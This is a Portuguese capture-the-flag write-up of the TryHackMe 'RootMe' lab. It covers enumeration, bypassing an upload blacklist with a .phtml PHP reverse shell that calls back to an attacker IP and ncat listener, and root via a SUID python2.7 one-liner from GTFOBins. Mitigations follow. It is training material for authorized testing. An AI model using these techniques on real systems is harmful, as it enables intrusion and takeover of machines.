# RootMe — TryHackMe

> [!info] Metadados
> **Plataforma:** TryHackMe · **Dificuldade:** Easy · **Status:** gratuita · **Data:** 2026-08-04
> **Tags:** #web #file-upload #php #privesc #suid #linux
> **Autorizado:** Laboratório oficial do TryHackMe — teste conduzido em ambiente autorizado.

> [!warning] Sem spoilers sensíveis
> Flags foram **redigidas** (`THM{REDACTED}`). O foco deste write-up é o **raciocínio e a metodologia**, não as respostas.

---

## Resumo

A máquina expõe um servidor web Apache com PHP e um painel de upload de arquivos que tenta bloquear scripts PHP. A validação era baseada apenas em **blacklist de extensão**, contornável enviando o payload como `.phtml`, o que permitiu subir um reverse shell e obter acesso como `www-data`. A escalação de privilégios veio de um binário com bit **SUID** (`/usr/bin/python2.7`), abusado via GTFOBins para obter `root`.

**Caminho de ataque (resumido):**
`Enumeração` → `Bypass de upload (.phtml)` → `Foothold (www-data)` → `SUID no python2.7` → `root`

---

## 1. Enumeração

> Objetivo: entender a superfície do alvo antes de atacar. Ver [Enumeração](<../../Pentester Júnior/Fundamentos de Pentest/Pentest Guiado - Infraestrutura.md#enumeração>).

```bash
export TARGET=10.67.135.220
nmap -sV -sC -p 22,80 -oN nmap1.txt $TARGET
```

Resultado relevante:

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: HackIT - Home
```

**O que chamou atenção e por quê:**
- **80/HTTP (Apache + PHP):** superfície web é o caminho mais promissor; SSH (22) sem credenciais não ajuda no acesso inicial.
- A aplicação roda **PHP**, o que torna um webshell/reverse shell PHP um vetor viável **se** houver upload de arquivos.

Enumeração de diretórios revelou dois caminhos de interesse:

```bash
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirb/common.txt
```

- `/panel/` → página de **upload de arquivos**.
- `/uploads/` → onde os arquivos enviados são armazenados (e acessíveis via URL).

A combinação "upload + diretório público servido pelo Apache com PHP" é o cenário clássico de RCE via upload. Ver [Funções de Upload](<../../Pentester Júnior/Fundamentos de Pentest/Pentest Guiado - Web.md#funções-de-upload>).

---

## 2. Foothold (Acesso inicial)

**Hipótese:** se o `/panel/` aceitar um arquivo PHP e ele for salvo em `/uploads/` (interpretado pelo Apache), consigo executar código no servidor.

**Primeiro obstáculo:** ao enviar um `.php`, a aplicação respondeu que **PHP não é aceito** — há uma validação de extensão.

**Testes de bypass considerados** (validação por blacklist costuma ser incompleta — ver [Funções de Upload](<../../Pentester Júnior/Fundamentos de Pentest/Pentest Guiado - Web.md#funções-de-upload>)):

| # | Técnica | Resultado |
|---|---|---|
| 1 | Extensão alternativa interpretada como PHP: `.phtml` | ✅ **Funcionou** |
| 2 | Dupla extensão: `shell.php.png` | ❌ Não executou |
| 3 | Falsificar o `Content-Type`/MIME na requisição | ❌ Não passou |

> [!note] Por que o `.phtml` passou
> A blacklist bloqueava `.php`, mas o Apache com `mod_php` frequentemente também interpreta `.phtml` como PHP. Como a lista negra não cobria essa extensão, o arquivo foi aceito **e** executado — o erro clássico de validar por blacklist em vez de whitelist.

**Exploração** — subi o [`php-reverse-shell` do pentestmonkey](https://github.com/pentestmonkey/php-reverse-shell) como `reverse_shell.phtml`, com o IP apontando para a minha interface da VPN (`tun0`):

```php
$ip   = '192.168.192.4';  // IP da tun0 (VPN do THM), NÃO o IP local
$port = 4444;
```

Listener na máquina atacante:

```bash
ncat -lvnp 4444
```

Depois de enviar o arquivo pelo `/panel/`, acessei-o em `http://$TARGET/uploads/reverse_shell.phtml` para disparar a conexão de volta.

**Prova de acesso:**

```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Flag de usuário:**

```bash
find / -name user.txt 2>/dev/null
```

```
flag 1 = THM{REDACTED}
```

> [!tip] Armadilhas de VPN que me custaram tempo
> Reverse shell em lab com VPN **precisa** usar o IP da `tun0` no payload (não o IP da Wi-Fi/local) e, no host atacante, o **firewall local** (UFW/iptables) tende a derrubar a conexão de entrada. Liberar a porta só na `tun0` resolve:
> ```bash
> sudo ufw allow in on tun0 to any port 4444 proto tcp
> ```

---

## 3. Escalação de Privilégios

> Com shell como `www-data`, o próximo passo é procurar caminhos para `root`.

**Enumeração pós-acesso** — procurei binários com bit **SUID** pertencentes ao root:

```bash
find / -user root -perm /4000 2>/dev/null
```

Retorno de interesse:

```
/usr/bin/python2.7
```

**Vetor identificado:** um interpretador Python com SUID de root é um vetor de privesc conhecido. Consultando o [GTFOBins](https://gtfobins.github.io/gtfobins/python/#suid), Python com SUID pode iniciar um shell preservando o UID efetivo de root (`-p` no `sh` evita o drop de privilégios).

**Exploração:**

```bash
/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

**Prova de root:**

```
$ id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
```

```bash
cat /root/root.txt
```

```
flag 2 = THM{REDACTED}
```

---

## 4. Mitigação

> Como o defensor teria quebrado cada elo desta cadeia.

- **Bypass de upload (`.phtml`):** validar por **whitelist** de extensões (ex: só `.jpg`, `.png`), verificar o *magic number* real do arquivo e **não** confiar em blacklist. (Ref: **CWE-434 – Unrestricted Upload of File with Dangerous Type** · **OWASP File Upload Cheat Sheet**)
- **Uploads em diretório executável:** armazenar arquivos enviados **fora da raiz web** ou em um diretório onde o Apache **não interprete PHP** (`php_admin_flag engine off` no `/uploads/`). Renomear o arquivo para um identificador aleatório. Isso sozinho já neutralizaria o webshell.
- **SUID em `python2.7`:** nenhum interpretador de propósito geral deveria ter bit SUID. Remover o SUID (`chmod u-s /usr/bin/python2.7`) e aplicar o **princípio do menor privilégio**. (Ref: **CWE-250 – Execution with Unnecessary Privileges**)
- **Defesa em profundidade:** rodar o Apache/PHP com usuário restrito e monitorar a criação de processos-filho anômalos (um `sh` spawnado pelo processo web é um forte indicador de webshell).

---

## 5. Lições aprendidas

- Validação de upload por **blacklist** quase sempre tem uma extensão esquecida — `.phtml`, `.php5`, `.phar` são candidatos clássicos quando `.php` é bloqueado.
- Em labs com VPN, os dois primeiros suspeitos quando o reverse shell "não conecta" são **IP errado (usar a `tun0`)** e **firewall local bloqueando a entrada**.
- `find / -user root -perm /4000` + **GTFOBins** é um dos primeiros checks de privesc em Linux, e resolve uma grande fatia das máquinas easy.

---

## Referências

- Room: [TryHackMe — RootMe](https://tryhackme.com/room/rrootme)
- [pentestmonkey/php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell)
- [GTFOBins — python (SUID)](https://gtfobins.github.io/gtfobins/python/#suid)
- Notas relacionadas: [Funções de Upload](<../../Pentester Júnior/Fundamentos de Pentest/Pentest Guiado - Web.md#funções-de-upload>) · [RCE (Remote Code Execution)](<../../Pentester Júnior/Fundamentos de Pentest/Pentest Guiado - Web.md#rce-remote-code-execution>) · [Enumeração](<../../Pentester Júnior/Fundamentos de Pentest/Pentest Guiado - Infraestrutura.md#enumeração>)
